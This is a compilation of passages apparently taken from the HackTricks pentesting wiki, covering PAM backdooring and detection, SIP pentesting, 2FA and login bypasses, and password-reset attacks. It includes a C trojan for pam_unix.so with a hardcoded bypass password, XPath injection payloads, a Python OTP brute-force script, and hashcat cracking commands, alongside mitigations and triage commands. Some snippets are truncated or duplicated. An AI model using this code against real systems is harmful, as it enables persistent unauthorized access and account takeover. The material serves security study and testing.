`pam_exec` receives PAM metadata in environment variables such as `PAM_USER`, `PAM_RHOST`, `PAM_SERVICE`, `PAM_TTY`, and `PAM_TYPE`. With `expose_authtok`, the helper can read up to `PAM_MAX_RESP_SIZE` bytes of the password from `stdin` during `auth` or `password` phases. If you want the helper to run with the effective UID instead of the real UID, add `seteuid`. Practical notes follow the module types and `type=` filter documented for `pam_exec`: - `session optional pam_exec.so ...` is better for **post-login actions** such as re-opening sockets or spawning a detached daemon. - `auth optional pam_exec.so quiet expose_authtok ...` is the usual choice for **credential capture** because it runs before the session opens. - `type=session` or `type=auth` can be used to constrain execution to a specific PAM phase and avoid noisy double …

> Source: HackTricks

---

## Compilation Cheatsheet

The sketch below uses Linux-PAM's `pam_sm_authenticate()` service entry point and `pam_get_authtok()` to access the authentication token. Sample `pam_unix.so` trojan ```c #define _GNU_SOURCE #include <security/pam_modules.h> #include <security/pam_ext.h> #include <dlfcn.h> #include <stdio.h> #include <fcntl.h> #include <string.h> #include <unistd.h> static void *real_module; static int (*orig_auth)(pam_handle_t *, int, int, const char **); static int (*orig_setcred)(pam_handle_t *, int, int, const char **); static const char *MAGIC = "Sup3rS3cret!"; static int load_original(void) { if (real_module) return 0; real_module = dlopen("/lib/security/pam_unix.so.bak", RTLD_NOW | RTLD_LOCAL); if (!real_module) return -1; orig_auth = dlsym(real_module, "pam_sm_authenticate"); orig_setcred = dlsym(real_module, "pam_sm_setcred"); return (orig_auth && orig_setcred) ? 0 : -1; } PAM_EXTERN int pam_sm_authenticate(pam_handle_t *pamh, int flags, int argc, const char **argv) { const char *user = NULL, *pass = NULL; pam_get_user(pamh, &user, NULL); pam_get_authtok(pamh, PAM_AUTHTOK, &pass, NULL); /* Magic pwd → immediate success */ if(pass && strcmp(pass, MAGIC) == 0) return PAM_SUCCESS; /* …
```

> Source: HackTricks

---

## Detection

For package-integrity checks, RPM verifies installed-file metadata, `debsums -s` reports checksum errors, and `dpkg -S` in the triage block queries package ownership; the audit watch syntax records writes and attribute changes to a path. * Compare MD5/SHA256 of `pam_unix.so` against distro package. * `rpm -V pam` or `debsums -s libpam-modules` to spot replaced libraries without manual hashing. * Check for world-writable or unusual ownership under `/lib/security/`. * `auditd` rule: `-w /lib/security/pam_unix.so -p wa -k pam-backdoor`. * Grep PAM configs for unexpected modules: `grep -R "pam_[a-z].*\.so" /etc/pam.d/ | grep -v pam_unix`.

> Source: HackTricks

---

## Quick triage commands (post-compromise or threat hunting)

```bash
# 1) Spot alien PAM objects find /{lib,usr/lib,usr/local/lib}{,64}/security -type f -printf '%p %s %M %u:%g %TY-%Tm-%Td\n' | grep -E 'pam_|libselinux' # 2) Verify package integrity command -v rpm >/dev/null && rpm -V pam || debsums -s libpam-modules # 3) Identify non-packaged PAM modules for f in /{lib,usr/lib,usr/local/lib}{,64}/security/*.so; do dpkg -S "$f" >/dev/null 2>&1 || echo "UNPACKAGED: $f"; done # 4) Look for stealth config edits grep -R "pam_.*\.so" /etc/pam.d/ | grep -E 'plg|selinux|custom|exec'
```

> Source: HackTricks

---

## Recent tradecraft seen in the wild

Recent 2025 reporting on the **Plague** Linux backdoor showed the same core idea taken further: a malicious PAM component with a **static bypass password**, plus cleanup of SSH-related environment variables and shell history (`HISTFILE=/dev/null`) to reduce session traces after login. That is a useful hunting pattern because the backdoor logic may live in PAM while the stealth artifacts only appear **after** authentication succeeds.

> Source: HackTricks

---

## Surviving distro tooling: `authselect`

On RHEL and Fedora-family systems that use `authselect`, direct edits to generated files such as `/etc/pam.d/system-auth` or `/etc/pam.d/password-auth` may be **overwritten by `authselect`**. For persistence, operators often patch the active custom profile under `/etc/authselect/custom/<profile>/` and then re-select it. Typical workflow when you have root:

```bash
# Inspect the active profile first authselect current # If a custom profile already exists, edit its PAM templates instead of system-auth directly find /etc/authselect/custom -maxdepth 2 -type f \( -name 'system-auth' -o -name 'password-auth' \) -ls # Regenerate the PAM files after modifying the active custom profile authselect apply-changes
```

This matters for both offense and triage: if `/etc/pam.d/system-auth` contains the banner `Generated by authselect` and `Do not modify this file manually`, then the real persistence point may live under `/etc/authselect/custom/` rather than in `/etc/pam.d/`.

> Source: HackTricks

---

## Basic Information

**PAM (Pluggable Authentication Modules)** acts as a security mechanism that **verifies the identity of users attempting to access computer services**, controlling their access based on various criteria. It's akin to a digital gatekeeper, ensuring that only authorized users can engage with specific services while potentially limiting their usage to prevent system overloads.

> Source: HackTricks

---

## Configuration Files

- **Solaris** supports the legacy central file `/etc/pam.conf`, but current guidance prefers service files under `/etc/pam.d`. - **Linux systems** prefer a directory approach, storing service-specific configurations within `/etc/pam.d`. For instance, the configuration file for the login service is found at `/etc/pam.d/login`. An example of a PAM configuration for the login service might look like this:

```
auth required /lib/security/pam_securetty.so auth required /lib/security/pam_nologin.so auth sufficient /lib/security/pam_ldap.so auth required /lib/security/pam_unix_auth.so try_first_pass account sufficient /lib/security/pam_ldap.so account required /lib/security/pam_unix_acct.so password required /lib/security/pam_cracklib.so password required /lib/security/pam_ldap.so password required /lib/security/pam_pwdb.so use_first_pass session required /lib/security/pam_unix_session.so
```

> Source: HackTricks

---

## **PAM Management Realms**

These realms, or management groups, include **auth**, **account**, **password**, and **session**, each responsible for different aspects of the authentication and session management process: - **Auth**: Validates user identity, often by prompting for a password. - **Account**: Handles account verification, checking for conditions like group membership or time-of-day restrictions. - **Password**: Manages password updates, including complexity checks or dictionary attacks prevention. - **Session**: Manages actions during the start or end of a service session, such as mounting directories or setting resource limits.

> Source: HackTricks

---

## **PAM Module Controls**

Controls dictate the module's response to success or failure, influencing the overall authentication process. These include: - **Required**: Failure of a required module results in eventual failure, but only after all subsequent modules are checked. - **Requisite**: Immediate termination of the process upon failure. - **Sufficient**: If no earlier `required` module failed, success returns immediately and skips the remaining modules in the same management group. - **Optional**: Only causes failure if it's the sole module in the stack.

> Source: HackTricks

---

## Example Scenario

In a setup with multiple auth modules, the process follows a strict order. If the `pam_securetty` module finds the login terminal unauthorized, root logins are blocked, yet all modules are still processed due to its "required" status. The `pam_env` sets environment variables, potentially aiding in user experience. The `pam_ldap` and `pam_unix` modules work together to authenticate the user, with `pam_unix` attempting to use a previously supplied password, enhancing efficiency and flexibility in authentication methods.

> Source: HackTricks

---

## Offensive Semantics That Matter

When analyzing or modifying PAM, the **location of an inserted rule** determines which stack sees it: - `include` and `substack` pull rules from other files, so editing `sshd` might only affect SSH while editing `system-auth`, `common-auth`, or another shared stack affects several services at once. - PAM also supports bracketed controls such as `[success=1 default=ignore]`. These can be abused to **skip one or more modules** after a successful custom check instead of visibly replacing `pam_unix.so`. - The `module-path` can be **absolute** (`/usr/lib/security/pam_custom.so`) or **relative** to the default PAM module directory. On modern Linux systems the real directories are often `/lib/security`, `/lib64/security`, `/usr/lib/security`, or multiarch paths like `/usr/lib/x86_64-linux-gnu/security`. Quick operator takeaway: always map the **full service graph** before patching. For example, `sshd -> password-auth -> system-auth` on some distros or `sshd -> system-remote-login -> system-login -> system-auth` on others means the same one-line implant may fan out much wider than intended.

> Source: HackTricks

---

## Basic Information

The BSD `rlogin` protocol provides a remote terminal over TCP port 513. Its trusted-host mechanism can bypass password authentication, and the protocol does not protect the session with modern transport encryption; use SSH instead for administration. **Default port:** 513/TCP

```
PORT STATE SERVICE 513/tcp open login
```

> Source: HackTricks

---

## Login

Install a client on Debian-based systems:

```bash
sudo apt-get install rsh-client
```

Then test an authorized account. If the server's trust configuration permits passwordless access, no password prompt will appear:

```bash
rlogin <IP> -l <username> # Explicitly test the privileged account only when it is in scope: rlogin <IP> -l root
```

Pay particular attention to privileged accounts and trust entries in `/etc/hosts.equiv` and users' `.rhosts` files. RFC 1282 warns that passwordless trusted-host authentication is dangerous because a compromised trusted host can expose accounts on every server that trusts it.

> Source: HackTricks

---

## SIP response codes

- **1xx (Provisional Responses)**: These responses indicate that the request was received, and the server is continuing to process it. - 100 Trying: The request was received, and the server is working on it. - 180 Ringing: The callee is being alerted and will take the call. - 183 Session Progress: Provides information about the progress of the call. - **2xx (Successful Responses)**: These responses indicate that the request was successfully received, understood, and accepted. - 200 OK: The request was successful, and the server has fulfilled it. - 202 Accepted: The request was accepted for processing, but it hasn't been completed yet. - **3xx (Redirection Responses)**: These responses indicate that further action is required to fulfill the request, typically by contacting an alternate resource. - 300 Multiple Choices: There are multiple options available, and the user or client must choose one. - 301 Moved Permanently: The requested resource has been assigned a new permanent URI. - 302 Moved Temporarily: The requested resource is temporarily available at a different URI. - 305 Use Proxy: The request must be sent to a specified proxy. - **4xx (Client Error Responses)**: These …

> Source: HackTricks

---

## Call Example

<figure><img src="../../../images/image (1101).png" alt=""><figcaption></figcaption></figure> > [!TIP] > It's not mentioned, but User B needs to have sent a **REGISTER message to Proxy 2** before he is able to receive calls.

> Source: HackTricks

---

## SIP Security and Pentesting Notes

This section adds practical, protocol-specific tips without duplicating the broader VoIP guidance. For end-to-end VoIP attacking methodology, tools and scenarios, see:

> Source: HackTricks

---

## DoS quick checks (protocol level)

- Flooding INVITE, REGISTER or malformed messages can exhaust transaction processing. - Simple rate-limiting example for UDP/5060 (Linux iptables hashlimit):

```bash
# Limit new SIP packets from a single IP to 20/s with burst 40 iptables -A INPUT -p udp --dport 5060 -m hashlimit \ --hashlimit-name SIP --hashlimit 20/second --hashlimit-burst 40 \ --hashlimit-mode srcip -j ACCEPT iptables -A INPUT -p udp --dport 5060 -j DROP
```

> Source: HackTricks

---

## Fingerprinting and Discovery

- Send an OPTIONS request and review `Allow`, `Supported`, `Server` and `User-Agent` headers to fingerprint devices and stacks:

```bash
# nmap NSE (UDP 5060 by default) sudo nmap -sU -p 5060 --script sip-methods <target> # Minimal raw OPTIONS over UDP printf "OPTIONS sip:<target> SIP/2.0\r\nVia: SIP/2.0/UDP attacker;branch=z9\r\nFrom: <sip:probe@attacker>;tag=1\r\nTo: <sip:probe@<target>>\r\nCall-ID: 1@attacker\r\nCSeq: 1 OPTIONS\r\nMax-Forwards: 70\r\nContact: <sip:probe@attacker>\r\nContent-Length: 0\r\n\r\n" | nc -u -w 2 <target> 5060
```

> Source: HackTricks

---

## Hardening checklist (SIP-specific)

- Prefer TLS for signaling and SRTP/DTLS-SRTP for media; disable cleartext where feasible. - Enforce strong passwords and digest algorithms (SHA-256/512-256 where supported; avoid MD5). - For Asterisk: - chan_sip: `alwaysauthreject=yes`, `allowguest=no`, per-endpoint `permit`/`deny` CIDR ACLs. - PJSIP: do not create an `anonymous` endpoint unless needed; enforce endpoint `acl`/`media_acl`; enable fail2ban or equivalent. - Topology hiding on SIP proxies (e.g., outbound proxy/edge SBC) to reduce information leakage. - Strict `OPTIONS` handling and rate limits; disable unused methods (e.g., `MESSAGE`, `PUBLISH`) if not required.

> Source: HackTricks

---

## Recent, relevant SIP-stack CVE to watch (Asterisk PJSIP)

- CVE-2024-35190 (published May 17, 2024): In specific Asterisk releases, `res_pjsip_endpoint_identifier_ip` could misidentify unauthorized SIP requests as a local endpoint, potentially enabling unauthorized actions or information exposure. Fixed in 18.23.1, 20.8.1 and 21.3.1. Validate your PBX version when testing and report responsibly.

> Source: HackTricks

---

## SDP/ICE candidate parsing as an RCE surface

SIP endpoints often parse **embedded SDP** from `INVITE` requests before authentication or user interaction. If optional **ICE** support is enabled, `a=candidate:` attributes become an extra parser attack surface that is easy to miss during reviews because the bug lives in the **SDP helper**, not in the top-level SIP state machine. - **Reachability pattern**: `INVITE` over UDP/5060 -> `Content-Type: application/sdp` -> SDP line starting with `a=candidate:` -> ICE-specific parser. - **Common bug class**: copy the full candidate line into a **fixed stack buffer** with `memcpy`/`strcpy` and then NUL-terminate it **without checking the destination size**. - **Exploit validation on ARM**: build the candidate as `a=candidate:` + fill bytes + register markers, then confirm control of saved registers / `pc` in the crash dump. When the exact prefix length matters, count protocol bytes first. - **Why this matters**: SIP parsers frequently run as a privileged monolithic process inside phones/PBX components, so a parser bug in a rarely-used feature can still become **unauthenticated RCE**. Minimal malformed body pattern: ```text c=IN IP4 192.0.2.10 m=audio 40000 RTP/AVP 0 a=rtpmap:0 …
```

> Source: HackTricks

---

## SIP Digest Authentication: algorithms and cracking

- SIP commonly uses HTTP-Digest style auth. Historically MD5 (and MD5-sess) are prevalent; newer stacks support SHA-256 and SHA-512/256 per RFC 8760. Prefer these stronger algorithms in modern deployments and disable MD5 when possible. - Offline cracking from a PCAP is practical for weak MD5 digests. After extracting the challenge/response, you can use Hashcat mode 11400 (SIP digest, MD5):

```bash
# Example hash format (single line) # username:realm:method:uri:nonce:cnonce:nc:qop:response echo 'alice:example.com:REGISTER:sip:example.com:abcdef:11223344:00000001:auth:65a8e2285879283831b664bd8b7f14d4' > sip.hash # Crack with a wordlist hashcat -a 0 -m 11400 sip.hash /path/to/wordlist.txt
```

> [!NOTE] > RFC 8760 defines SHA-256 and SHA-512/256 for HTTP Digest (used by SIP). Adoption is uneven; ensure your tools handle these when targeting modern PBXs.

> Source: HackTricks

---

## SIP over TLS (SIPS) and over WebSockets

- Signaling encryption: - `sips:` URIs and TCP/TLS typically on 5061. Verify certificate validation on endpoints; many accept self-signed or wildcard certs, enabling MitM in weak deployments. - WebRTC softphones often use SIP over WebSocket per RFC 7118 (`ws://` or `wss://`). If the PBX exposes WSS, test authentication and CORS, and ensure rate limits are enforced on the HTTP front end as well.

> Source: HackTricks

---

## Username/Extension Enumeration Behavior

- Enumeration typically abuses differences between `401/407` vs `404/403` on `REGISTER`/`INVITE`. Harden servers to reply uniformly. - Asterisk chan_sip: set `alwaysauthreject=yes` (general) to avoid disclosing valid users. In newer Asterisk (PJSIP), guest calling is disabled unless an `anonymous` endpoint is defined and similar "always auth reject" behavior is the default; still enforce network ACLs and fail2ban at the perimeter.

> Source: HackTricks

---

## **IP Address Impersonation**

Impersonating the victim's IP address through the **X-Forwarded-For** header can bypass restrictions.

> Source: HackTricks

---

## **Access Control Flaws with Backup Codes**

Immediate generation and potential unauthorized retrieval of backup codes upon 2FA activation, especially with CORS misconfigurations/XSS vulnerabilities, poses a risk.

> Source: HackTricks

---

## **Client-Side Rate Limit Circumvention**

If throttling exists only in JavaScript, replay the request directly and verify whether the server independently enforces per-account, per-session, and broader abuse limits.

> Source: HackTricks

---

## **Code Resend Limit Reset**

Resending the code resets the rate limit, facilitating continued brute force attempts.

> Source: HackTricks

---

## **Infinite OTP Regeneration**

Endless OTP generation with simple codes allows brute force by retrying a small set of codes.

> Source: HackTricks

---

## **Rate Limit Absence**

The lack of a limit on the number of code attempts allows for brute force attacks, though potential silent rate limiting should be considered. Note that even if a rate limit is in place you should try to see if the response is different when the valid OTP is sent. In [**this post**](https://mokhansec.medium.com/the-2-200-ato-most-bug-hunters-overlooked-by-closing-intruder-too-soon-505f21d56732), the bug hunter discovered that even if a rate limit is triggered after 20 unsuccessful attempts by responding with 401, if the valid one was sent a 200 response was received.

> Source: HackTricks

---

## **SMS Code Resend Costs**

Excessive resending of codes via SMS incurs costs to the company, though it does not bypass 2FA.

> Source: HackTricks

---

## **Slow Brute Force**

A slow brute force attack is viable where flow rate limits exist without an overarching rate limit.

> Source: HackTricks

---

## **Decoy Requests**

Utilizing decoy requests to obfuscate brute force attempts or mislead rate limiting mechanisms adds another layer to bypass strategies. Crafting such requests requires a nuanced understanding of the application's security measures and rate limiting behaviours.

> Source: HackTricks

---

## **Direct Endpoint Access**

See [Proxmox VE](../network-services-pentesting/pentesting-web/proxmox-ve.md#tfa-state-confusion-to-a-full-api-ticket) for a product-specific example of client-selected TFA state. Try the post-login endpoint directly and verify that the server—not only the UI—requires completion of the MFA state. If an application incorrectly trusts navigation metadata, also test the correctly spelled HTTP **`Referer` header**; a secure implementation must not use it as proof of MFA.

> Source: HackTricks

---

## **Exposure of Token**

Investigate whether the token is disclosed in a response from the web application.

> Source: HackTricks

---

## **Handling of Previous Sessions**

Terminating existing sessions upon 2FA activation secures accounts against unauthorized access from compromised sessions.

> Source: HackTricks

---

## **Information Disclosure on 2FA Page**

Sensitive information disclosure (e.g., phone number) on the 2FA verification page is a concern.

> Source: HackTricks

---

## **OAuth Platform Compromise**

Check whether a federated **OAuth/OIDC** login path enforces an assurance level equivalent to the application's password-plus-MFA path. Control of the upstream identity account may bypass the application's local MFA only when the relying party accepts that weaker federated session.

> Source: HackTricks

---

## **Password Reset Disabling 2FA**

A process demonstrating a potential bypass method involves account creation, 2FA activation, password reset, and subsequent login without the 2FA requirement.

> Source: HackTricks

---

## **Password Reset Mechanism**

Investigating the password reset function, which logs a user into the application post-reset, for its potential to allow multiple resets using the same link is crucial. Logging in with the newly reset credentials might bypass 2FA.

> Source: HackTricks

---

## **Race Condition Exploitation**

Send the same OTP or recovery code concurrently and verify that validation and consumption are atomic. A race exists if more than one request can redeem a single-use value.

> Source: HackTricks

---

## **Session Manipulation**

Initiate sessions for two authorized test accounts, complete MFA in one, and verify that its completion state cannot be transplanted into the other session. The backend must bind the MFA result to the same account and pre-authentication session.

> Source: HackTricks

---

## **Token Reuse**

Reutilizing previously used tokens for authentication within an account can be effective.

> Source: HackTricks

---

## **Utilization of Unused Tokens**

Test whether an unused token generated for your own test account is incorrectly accepted for another authorized test account. This checks that OTPs are bound to the correct account, session, purpose, and transaction.

> Source: HackTricks

---

## **API Endpoints**

Older API versions, indicated by /v\*/ directory paths, may be vulnerable to 2FA bypass methods.

> Source: HackTricks

---

## **Subdomains**

Test whether subdomains expose older applications or authentication paths that lack the current MFA requirement.

> Source: HackTricks

---

## OTP Construction errors

If the OTP is derived only from predictable or client-supplied data, a user may be able to reproduce it. Verify that codes are generated from a cryptographically secure secret, are short-lived, single-use, and bound to the correct account and action.

> Source: HackTricks

---

## The CTF

In the [**original CTF**](https://blog.orange.tw/posts/2018-10-hitcon-ctf-2018-one-line-php-challenge/) where this technique is described, winning the race was not enough: the loaded content also needed to start with the string `@<?php`. The default `session.upload_progress.prefix` adds `upload_progress_` before the attacker-controlled key in the serialized session data, producing content such as `upload_progress_controlledcontentbyattacker`. The trick to **remove the initial prefix** was to **base64encode the payload 3 times** and then decode it via `convert.base64-decode` filters, this is because when **base64 decoding PHP will remove the weird characters**, so after 3 times **only** the **payload** **sent** by the attacker will **remain** (and then the attacker can control the initial part). More information is available in the original writeup and the final exploit.\ Another writeup in [https://spyclub.tech/2018/12/21/one-line-and-return-of-one-line-php-writeup/](https://spyclub.tech/2018/12/21/one-line-and-return-of-one-line-php-writeup/)

> Source: HackTricks

---

## **Bypass regular login**

See [Proxmox VE](../../network-services-pentesting/pentesting-web/proxmox-ve.md#root-cause-chain) for a product-specific example of authentication state confusion. If you find a login page, test the following authentication and authorization failure modes. - Check for **comments** inside the page (scroll down and to the right?) - Check if you can **directly access the restricted pages** - Check to **not send the parameters** (do not send any or only 1) - Check the **PHP comparisons error:** `user[]=a&pwd=b` , `user=a&pwd[]=b` , `user[]=a&pwd[]=b` - **Change the content type to JSON** and send JSON values, including Boolean values. - If you get a response saying that POST is not supported you can try to send the **JSON in the body but with a GET request** with `Content-Type: application/json` - Check for a Node.js object-parsing issue with payloads such as `password[password]=1`. - In a vulnerable `mysqljs/mysql` construction, the object can produce a condition similar to: `SELECT id, username, LEFT(password, 8) AS snipped_password, email FROM accounts WHERE username = 'admin' AND password = password = 1;`. The chained comparison may evaluate as true. - If you can send a JSON …

> Source: HackTricks

---

## No SQL Injection authentication bypass

[Here you can find several tricks to bypass the login via **No SQL Injections**](../nosql-injection.md#basic-authentication-bypass)**.** As the NoSQL Injections requires to change the parameters value, you will need to test them manually.

> Source: HackTricks

---

## Redirects

Pages usually redirect users after login. Check whether the destination can be altered to cause an [**Open Redirect**](../open-redirect.md), especially when authorization codes or other secrets could be sent through the redirect flow.

> Source: HackTricks

---

## ASP.NET execution after redirect (EAR)

Do not assume that a `30x` response means the protected ASP.NET page stopped processing. In **execution after redirect** (CWE-698), the application recognizes an unauthenticated request and sets a redirect, but protected rendering or actions still run in the original response. The high-risk ASP.NET pattern is `Response.Redirect(url, false)` followed by `HttpApplication.CompleteRequest()`. The `false` `endResponse` argument explicitly avoids terminating the current page, while `CompleteRequest()` advances the ASP.NET HTTP pipeline toward `EndRequest`; it does **not** abort the current call stack or guarantee that later page-lifecycle callbacks and rendering cannot run. A `return` after the helper only exits that method.

```csharp
if (!IsAuthenticated()) { Response.Redirect("/login.aspx", false); Context.ApplicationInstance.CompleteRequest(); return; }
```

rences)[[6]](#references)[[7]](#references)</sup>

```csharp
if (!IsAuthenticated()) { Response.Redirect("/login.aspx", false); Context.ApplicationInstance.CompleteRequest(); return; }
```

Test the raw response with redirect following disabled. Compare status, `Location`, body length, and body markers against a normal redirect; …

> Source: HackTricks

---

## Remember Me

If the page has "**Remember Me**" functionality check how is it implemented and see if you can abuse it to **takeover other accounts**.

> Source: HackTricks

---

## SQL Injection authentication bypass

[Here you can find several tricks to bypass the login via **SQL injections**](../sql-injection/index.html#authentication-bypass). In the following page you can find a **custom list to try to bypass login** via SQL Injections:

> Source: HackTricks

---

## XPath Injection authentication bypass

[Here you can find several tricks to bypass the login via **XPath Injection.**](../xpath-injection.md#authentication-bypass)

```
' or '1'='1 ' or ''=' ' or 1]%00 ' or /* or ' ' or "a" or ' ' or 1 or ' ' or true() or ' 'or string-length(name(.))<10 or' 'or contains(name,'adm') or' 'or contains(.,'adm') or' 'or position()=2 or' admin' or ' admin' or '1'='2
```

> Source: HackTricks

---

## **Brute Force Password Reset Token**

- Attempting to brute-force the reset token using tools like Burpsuite and IP-Rotator to bypass IP-based rate limits. - **Mitigation Steps**: - Implement robust rate-limiting and account lockout mechanisms. - Monitor for suspicious activities indicative of brute-force attacks.

> Source: HackTricks

---

## **Changing the Email and Password of Any User Through API Parameters**

- Attackers can modify email and password parameters in API requests to change account credentials.

```php
POST /api/changepass [...] ("form": {"email":"victim@email.tld","password":"12345678"})
```

- **Mitigation Steps**: - Ensure strict parameter validation and authentication checks. - Implement robust logging and monitoring to detect and respond to suspicious activities.

> Source: HackTricks

---

## **Find out How Password Reset Token is Generated**

- Understanding the pattern or method behind token generation can lead to predicting or brute-forcing tokens. Some options: - Based Timestamp - Based on the UserID - Based on email of User - Based on Firstname and Lastname - Based on Date of Birth - Based on Cryptography - Also request several reset links in parallel and compare them. Identical tokens, deterministic increments, or "one-time" links that remain valid after first use usually indicate a race condition or a state machine bug. - **Mitigation Steps**: - Use strong, cryptographic methods for token generation. - Ensure sufficient randomness and length to prevent predictability. - **Tools**: Use Burp Sequencer to analyze the randomness of tokens, and Turbo Intruder / Burp Repeater group-send to test parallel issuance and reuse.

> Source: HackTricks

---

## **Guessable UUID**

- If UUIDs (version 1) are guessable or predictable, attackers may brute-force them to generate valid reset tokens. Check: - **Mitigation Steps**: - Use GUID version 4 for randomness or implement additional security measures for other versions. - **Tools**: Use [guidtool](https://github.com/intruder-io/guidtool) for analyzing and generating GUIDs.

> Source: HackTricks

---

## **Missing "token was generated" check**

- A subtle variant appears when the reset endpoint compares the attacker-supplied token with the value stored in the database, but never verifies that a reset flow was actually started. - If the default stored value is `NULL` or an empty string, try sending `null`, `""`, omitting the field entirely, or using the string `"null"`. - This bug is especially interesting on recently created accounts or on accounts where the application initializes `tokenExpiry` during account creation instead of during the reset flow.

```json
{ "user": { "email": "victim@example.com", "tempToken": null, "password": "NewP@ssw0rd!" } }
```

- **Mitigation Steps**: - Ensure that tokens are bound to the user session or other user-specific attributes. - Reject reset attempts unless the server recorded a live reset request for that account.

> Source: HackTricks

---

## **No Rate Limiting: Email Bombing**

- Lack of rate limiting on password reset requests can lead to email bombing, overwhelming the user with reset emails. - **Mitigation Steps**: - Implement rate limiting based on IP address or user account. - Use CAPTCHA challenges to prevent automated abuse.

> Source: HackTricks

---

## **OTP rate limit bypass by changing your session**

- If the site tracks failed OTP attempts only in the current session and uses a weak OTP (four digits or fewer), rotating the session may bypass the attempt counter and enable brute force. - **exploitation**: - just request a new session token after getting blocked by the server. - **Example** code that exploits this bug by randomly guessing the OTP (when you change the session the OTP will change as well, and so we will not be able to sequentially bruteforce it!): ``` python # Authentication bypass by password reset # by coderMohammed import requests import random from time import sleep headers = { "User-Agent": "Mozilla/5.0 (iPhone14,3; U; CPU iPhone OS 15_0 like Mac OS X) AppleWebKit/602.1.50 (KHTML, like Gecko) Version/10.0 Mobile/19A346 Safari/602.1", "Cookie": "PHPSESSID=mrerfjsol4t2ags5ihvvb632ea" } url = "http://10.10.12.231:1337/reset_password.php" logout = "http://10.10.12.231:1337/logout.php" root = "http://10.10.12.231:1337/" parms = dict() ter = 0 phpsessid = "" print("[+] Starting attack!") sleep(3) print("[+] This might take around 5 minutes to finish!") try: while True: parms["recovery_code"] = f"{random.randint(0, 9999):04}" # random number from 0 - 9999 with 4 d …
```

> Source: HackTricks

---

## **Password Reset Poisoning**

- Attackers may manipulate the Host header during password reset requests to point the reset link to a malicious site. - **Impact**: Leads to potential account takeover by leaking reset tokens to attackers. - **Exploitation tips**: - Test not only `Host`, but also override headers such as `X-Forwarded-Host`, `Forwarded`, `X-Host`, and `X-Original-Host`. Reverse proxies and middleware sometimes build the reset URL from those values instead of from the canonical host. - If the reset request contains parameters such as `baseurl`, `return_to`, `redirect_uri`, `redirect_url`, `next`, or a tenant/domain selector, point them to an attacker-controlled host and inspect the email template. - Try the poisoning payload on the first request **and** on "resend reset link" endpoints. In several real cases only one of the two paths was vulnerable. - **Mitigation Steps**: - Validate the Host header against an allow-list of permitted domains. - Use secure, server-side methods to generate absolute URLs. - **Patch**: Use `$_SERVER['SERVER_NAME']` to construct password reset URLs instead of `$_SERVER['HTTP_HOST']`.

> Source: HackTricks

---

## **Password Reset Token Disclosure in API Responses**

- Some APIs return the reset token (`resetToken`, `tempToken`, `recoveryCode`) directly in the forgot-password response or in a secondary polling/debug endpoint. - This is usually an immediate ATO: trigger a reset for the victim, capture the token from the API response, then call the final reset endpoint without mailbox access. - Also inspect GraphQL responses, mobile APIs, websocket notifications, batch endpoints, and verbose error messages for leaked token values or token expiry metadata.

```http
POST /api/v1/account/forgot-password HTTP/1.1 Content-Type: application/json {"email":"victim@example.com"} HTTP/1.1 200 OK Content-Type: application/json {"tempToken":"4f89...","tokenExpiry":"<expiry-timestamp>","user":{"email":"victim@example.com"}}
```

> Source: HackTricks

---

## **Password Reset Token Leak Via Referrer**

- The HTTP referer header may leak the password reset token if it's included in the URL. This can occur when a user clicks on a third-party website link after requesting a password reset. - **Impact**: Potential account takeover if a third party receives and redeems the leaked reset token. - **Exploitation**: To check if a password reset token is leaking in the referer header, **request a password reset** to your email address and **click the reset link** provided. **Do not change your password** immediately. Instead, **navigate to a third-party website** (like Facebook or Twitter) while **intercepting the requests using Burp Suite**. Inspect the requests to see if the **referer header contains the password reset token**, as this could expose sensitive information to third parties.

> Source: HackTricks

---

## **Race / Reuse of One-Time Reset Tokens**

- Some applications invalidate reset tokens only after the password update finishes, or only in one worker/process. This makes supposedly one-time links reusable when the same token is submitted concurrently. - Practical checks: - Open the same reset link in two browsers and submit both almost at the same time. - Send two `POST /reset` requests in parallel with the same token but different passwords. - Complete the password change once, then replay the exact final request before following any redirect chain. - If two different passwords are accepted or the same token works twice, you likely found a race condition in token invalidation. - **Mitigation Steps**: - Invalidate the token atomically before or during the password update transaction. - Ensure the token is single-use across all workers and replicas.

> Source: HackTricks

---

## **Reset Token Expiration**

- Reset tokens should have an expiration time after which they become invalid. - **Mitigation Steps**: - Set a reasonable expiration time for reset tokens and strictly enforce it server-side.

> Source: HackTricks

---

## **Response Manipulation: Replace Bad Response With Good One**

- Manipulating HTTP responses to bypass error messages or restrictions. - **Mitigation Steps**: - Implement server-side checks to ensure response integrity. - Use secure communication channels like HTTPS to prevent man-in-the-middle attacks.

> Source: HackTricks

---

## **Session Invalidation in Logout/Password Reset**

- Ensuring that sessions are invalidated when a user logs out or resets their password. - **Mitigation Steps**: - Implement proper session management, ensuring that all sessions are invalidated upon logout or password reset.

> Source: HackTricks

---

## **Try Using Your Token**

- Testing if an attacker's reset token can be used in conjunction with the victim's email. - This usually appears when the application validates the token and the target account independently. Typical vulnerable patterns: - Step 1 (`/forgot-password`) issues a token tied to the attacker account. - Step 2 (`/reset-password`) accepts both `token` and `email` / `userId` / `username` from the client. - The backend checks that the token exists, but uses the attacker-controlled identifier to decide **which** password to change. - Practical mutations to test: - Keep your valid token but replace `email`, `userId`, `username`, `login`, or `accountId` with the victim's value. - Move the token between query string, JSON body, and headers while changing the victim identifier in the other location. - If the reset page first calls a "validate token" endpoint and then a separate "change password" endpoint, change the victim identifier only in the second request. - **Mitigation Steps**: - Bind the token to the account on the server side and derive the target user exclusively from that token. - Do not trust any account identifier submitted alongside the token unless it matches the token owner.

> Source: HackTricks

---

## **Using Expired Token**

- Testing whether expired tokens can still be used for password reset. - Check both the final reset endpoint and any intermediate "validate token" endpoint. Some applications reject the token on the UI step but still accept it on the JSON/API step that actually changes the password. - **Mitigation Steps**: - Implement strict token expiration policies and validate token expiry server-side.

> Source: HackTricks

---

## Arbitrary password reset via skipOldPwdCheck (pre-auth)

